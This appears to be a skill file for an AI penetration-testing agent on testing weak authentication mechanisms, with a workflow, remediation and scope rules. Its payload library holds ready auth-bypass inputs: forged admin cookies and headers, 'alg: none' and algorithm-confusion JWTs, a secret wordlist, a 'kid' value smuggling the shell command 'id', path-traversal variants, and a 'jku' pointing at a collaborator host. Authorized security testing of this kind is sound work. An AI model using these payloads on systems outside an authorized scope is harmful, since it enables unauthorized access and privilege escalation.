---
skill: weak-authentication-mechanism
name: Weak Authentication Mechanism Testing
version: 1.0.0
category: authentication
severity: critical
owasp: [A07:2021]
cwe: [CWE-287, CWE-306, CWE-307]
tags: [vapt, auth, mechanism]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, base64_encode]
inputs: [target, endpoints, auth_flow]
outputs: [findings.json, poc/, evidence/]
---

# Weak Authentication Mechanism

## Purpose
Detect authentication mechanisms that rely on client-side trust, weak
protocols, or broken logic — bypassable without credentials.

## When to Use
- Custom auth (not standard OIDC/SAML).
- Auth decisions made client-side.
- "Remember me" / "stay signed in" cookies.
- API keys, JWT, basic auth, digest auth.
- Single sign-on / SSO misconfigurations.
- Any endpoint where auth appears to be a boolean flag, header, or cookie
  the client controls.

## Preconditions & Signals
- Auth state stored in a client-readable cookie/localStorage without
  integrity protection.
- `X-User`, `X-Admin`, `X-Role`, `X-Authenticated` headers.
- JWT with `alg: none` or weak HMAC secret.
- Basic auth over HTTP.
- Passwordless flows with weak identifiers.
- Auth bypass via URL path (`/admin` vs `/admin/`, case, encoding).
- Client-side redirect checks (`?authed=true`).

## Agent Workflow
1. **Map auth flow** — `get_proxy_history` for the login sequence; identify
   every request/response and every client-controlled value involved.
2. **Identify trust boundaries** — which values does the server trust from
   the client? (cookies, headers, body fields, JWT claims, redirects).
3. **Test each weak mechanism**:
   - **Client-side auth flags**: set `authenticated=true` cookie/header,
     `role=admin`, `isAdmin=1`.
   - **JWT**: check `alg: none`, algorithm confusion (RS256→HS256),
     weak HMAC secret (wordlist), `kid` injection, `jku`/`x5u` abuse,
     expired token acceptance, claim tampering (`sub`, `role`, `admin`).
   - **Basic auth**: weak creds, no TLS, `Authorization` header replay.
   - **Session header spoofing**: `X-User`, `X-Admin`, `X-Auth-Token`.
   - **Passwordless**: predictable OTP, missing rate limit, OTP reuse.
   - **Path-based bypass**: `/admin`, `/admin/`, `/./admin`, `/admin/..;/admin`,
     `/Admin`, `/%2e/admin`, `//admin`, `/admin?`, `/admin#`.
   - **HTTP method bypass**: `POST /admin` vs `GET /admin`.
   - **Redirect-based**: `?redirect=/admin`, open redirect to internal.
   - **Auth via referer**: `Referer: https://target/admin`.
4. **Confirm** — access protected resource without valid credentials.
5. **Document** — the exact trust failure, request/response, protected
   data accessed.

## Payload Library

**Client-side auth flags**
```
Cookie: authenticated=true
Cookie: auth=1
Cookie: isAdmin=true
Cookie: role=admin
Cookie: user=admin
X-User: admin
X-Admin: true
X-Authenticated: true
X-Role: admin
X-Forwarded-User: admin
```

**JWT — `alg: none`**
```
Header: {"alg":"none","typ":"JWT"}
Payload: {"sub":"admin","role":"admin","exp":9999999999}
Token: base64url(header) + "." + base64url(payload) + "."
```

**JWT — algorithm confusion (RS256 → HS256)**
```
Header: {"alg":"HS256","typ":"JWT"}
Signature: HMAC-SHA256(public_key, header.payload)
```

**JWT — weak HMAC secret (wordlist)**
```
secrets
secret
password
admin
changeme
jwt_secret
your-256-bit-secret
```

**JWT — `kid` injection**
```
Header: {"alg":"HS256","kid":"../../dev/null"}
Header: {"alg":"HS256","kid":"|id"}
Header: {"alg":"HS256","kid":"key1"}
```

**JWT — `jku` / `x5u` abuse**
```
Header: {"alg":"RS256","jku":"https://COLLAB/jwks.json"}
```

**JWT — claim tampering**
```
{"sub":"admin"}
{"role":"admin"}
{"is_admin":true}
{"email_verified":true}
{"exp":9999999999}
```

**Basic auth probes**
```
Authorization: Basic <base64(user:pass)>
Authorization: Basic <base64(admin:admin)>
Authorization: Basic <base64(admin:)>
```

**Passwordless — predictable OTP**
```
000000
111111
123456
999999
<user-phone-last-6>
```

**Path-based bypass**
```
/admin
/admin/
/./admin
/Admin
/ADMIN
/%2e/admin
/%2fadmin
/admin/..;/admin
//admin
/admin?
/admin#
/admin/.
/admin%00
```

**Method bypass**
```
GET /admin HTTP/1.1
POST /admin HTTP/1.1
HEAD /admin HTTP/1.1
OPTIONS /admin HTTP/1.1
```

**Referer-based**
```
Referer: https://target/admin
Referer: https://target/admin/secret
```

**Redirect-based**
```
?redirect=/admin
?next=/admin
?return=/admin
?url=/admin
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| Protected resource accessed without creds | Auth bypass confirmed |
| JWT `alg:none` accepted | Critical confirmed |
| Client flag grants access | Confirmed |
| Path variant bypasses | Confirmed |
| Redirect to internal works without auth | Confirmed |

## False Positives
- Server ignores the flag (defence works).
- Resource is genuinely public.
- WAF blocks the probe (retry with encoding).

## Burp MCP Hooks
- `get_proxy_history` to capture the auth flow.
- `send_http1_request` for each probe variant (keep cookies/cookies jar
  consistent).
- `base64_encode` for Basic auth and JWT construction.
- `send_burp_collaborator` for JWT `jku`/`x5u` OOB.
- `get_burp_collaborator_interactions` to confirm OOB.

## Reporting
Mechanism, trust failure, payload, protected resource accessed,
impact (auth bypass, privilege escalation), CVSS (critical).

## Remediation
- Server-side session state; never trust client-provided auth flags.
- Strong JWT: reject `none`, pin algorithm, strong secret/key, validate
  `kid` against allowlist, no `jku`/`x5u`, short expiry.
- Enforce auth checks in middleware, not per-controller.
- Reject unknown headers.
- Canonicalise paths; deny by default.
- Use `Authorization` header, not cookies, for APIs where possible.

## Safety & Rules
- Authorized scope only.
- Do not access real user data after bypass; stop at proof.
- Use a test account and a disposable protected resource where possible.
- Do not exfiltrate real tokens/data.
- Log every request.

## References
- OWASP ASVS V2/V3
- CWE-287 / CWE-306 / CWE-307
- PortSwigger: "Authentication" and "JWT attacks"